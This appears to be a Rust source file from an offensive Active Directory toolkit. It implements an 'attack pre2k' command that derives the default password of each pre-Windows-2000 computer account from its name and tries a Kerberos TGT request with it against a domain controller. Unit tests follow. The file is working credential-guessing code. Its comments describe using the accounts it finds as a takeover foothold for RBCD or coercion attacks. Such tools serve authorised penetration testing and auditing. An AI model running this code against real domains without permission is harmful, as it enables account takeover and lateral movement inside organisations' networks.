//! `attack pre2k` — pre-Windows-2000 computer-account password check.
//!
//! A computer account that was pre-created (or created "assuming a
//! pre-Windows 2000 computer") and never joined keeps a *default* password:
//! the lowercase of its sAMAccountName without the trailing `$`, truncated to
//! 14 characters. This verb takes a list of candidate computer names, derives
//! that password for each, and tries a Kerberos AS-REQ as `NAME$`. A returned
//! TGT proves the default password is still live — the account can be taken
//! over (reset it, or use it as an RBCD/coercion foothold).
//!
//! Reuses the existing `adhammer_kerberos::asktgt` AS-REQ primitive; no new
//! protocol code. Candidates come from a caller-supplied list (`@file` or a
//! single name) — e.g. from `enum ldap-users`, BloodHound, or
//! `nxc ldap --computers` — so pre2k stays a focused, read-mostly auth probe.

use crate::ui;
use anyhow::{Context, Result};
use clap::Parser;

#[derive(Parser)]
pub(crate) struct Pre2kArgs {
    /// Kerberos realm (AD domain), e.g. `corp.local`.
    #[arg(long)]
    pub realm: String,
    /// KDC / domain-controller host or IP.
    #[arg(long)]
    pub kdc: String,
    /// Candidate computer accounts: `@path` to a file (one sAMAccountName per
    /// line, trailing `$` optional) or a single name.
    #[arg(long)]
    pub computers: String,
    /// Milliseconds to wait between attempts (avoid lockout noise).
    #[arg(long, default_value_t = 0)]
    pub delay_ms: u64,
}

/// The default pre-Windows-2000 password for a computer account: the lowercase
/// name without the trailing `$`, truncated to 14 characters.
fn default_pre2k_password(sam: &str) -> String {
    let base = sam.trim().trim_end_matches('$').to_ascii_lowercase();
    base.chars().take(14).collect()
}

/// Normalise a candidate to the `NAME$` sAMAccountName used for the AS-REQ.
fn computer_principal(sam: &str) -> String {
    let n = sam.trim().trim_end_matches('$');
    format!("{n}$")
}

fn parse_list(spec: &str) -> Result<Vec<String>> {
    if let Some(path) = spec.strip_prefix('@') {
        let text =
            std::fs::read_to_string(path).with_context(|| format!("read computers list {path}"))?;
        Ok(text
            .lines()
            .map(str::trim)
            .filter(|l| !l.is_empty() && !l.starts_with('#'))
            .map(|l| l.to_string())
            .collect())
    } else {
        Ok(vec![spec.trim().to_string()])
    }
}

pub(crate) async fn pre2k(a: Pre2kArgs) -> Result<()> {
    ui::header("pre-Windows-2000 computer-account check");
    let computers = parse_list(&a.computers)?;
    if computers.is_empty() {
        anyhow::bail!("no computer accounts to test (empty --computers)");
    }
    println!(
        "testing {} computer account(s) against {} (realm {})",
        computers.len(),
        a.kdc,
        a.realm
    );

    let mut vulnerable: Vec<String> = Vec::new();
    for (i, sam) in computers.iter().enumerate() {
        let principal = computer_principal(sam);
        let pw = default_pre2k_password(sam);
        match adhammer_kerberos::asktgt(&principal, &a.realm, &a.kdc, &pw).await {
            Ok(_) => {
                println!("  [VULNERABLE] {principal} — default password is live");
                vulnerable.push(principal);
            }
            Err(e) => {
                // Pre-auth failure = not the default password (expected for most).
                tracing::debug!("{principal}: {e}");
            }
        }
        if a.delay_ms > 0 && i + 1 < computers.len() {
            tokio::time::sleep(std::time::Duration::from_millis(a.delay_ms)).await;
        }
    }

    println!();
    if vulnerable.is_empty() {
        println!(
            "no pre2k-default computer accounts found among the {} tested.",
            computers.len()
        );
    } else {
        println!(
            "pre2k-vulnerable: {} account(s) still on the default password:",
            vulnerable.len()
        );
        for v in &vulnerable {
            println!("  {v}");
        }
        println!(
            "\nReset each (`attack abuse --action set-password` from a privileged context, or have the owner rejoin the host) — the default password is a free foothold (RBCD trustee / coercion)."
        );
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn derives_default_password() {
        assert_eq!(default_pre2k_password("WEB01$"), "web01");
        assert_eq!(default_pre2k_password("web01"), "web01");
        // Truncated to 14 chars.
        assert_eq!(
            default_pre2k_password("VERYLONGCOMPUTERNAME$"),
            "verylongcomput"
        );
        assert_eq!(
            default_pre2k_password("VERYLONGCOMPUTERNAME$")
                .chars()
                .count(),
            14
        );
    }

    #[test]
    fn principal_always_has_dollar() {
        assert_eq!(computer_principal("WEB01"), "WEB01$");
        assert_eq!(computer_principal("WEB01$"), "WEB01$");
    }

    #[test]
    fn parse_single_and_comments() {
        assert_eq!(parse_list("WEB01$").unwrap(), vec!["WEB01$".to_string()]);
    }
}
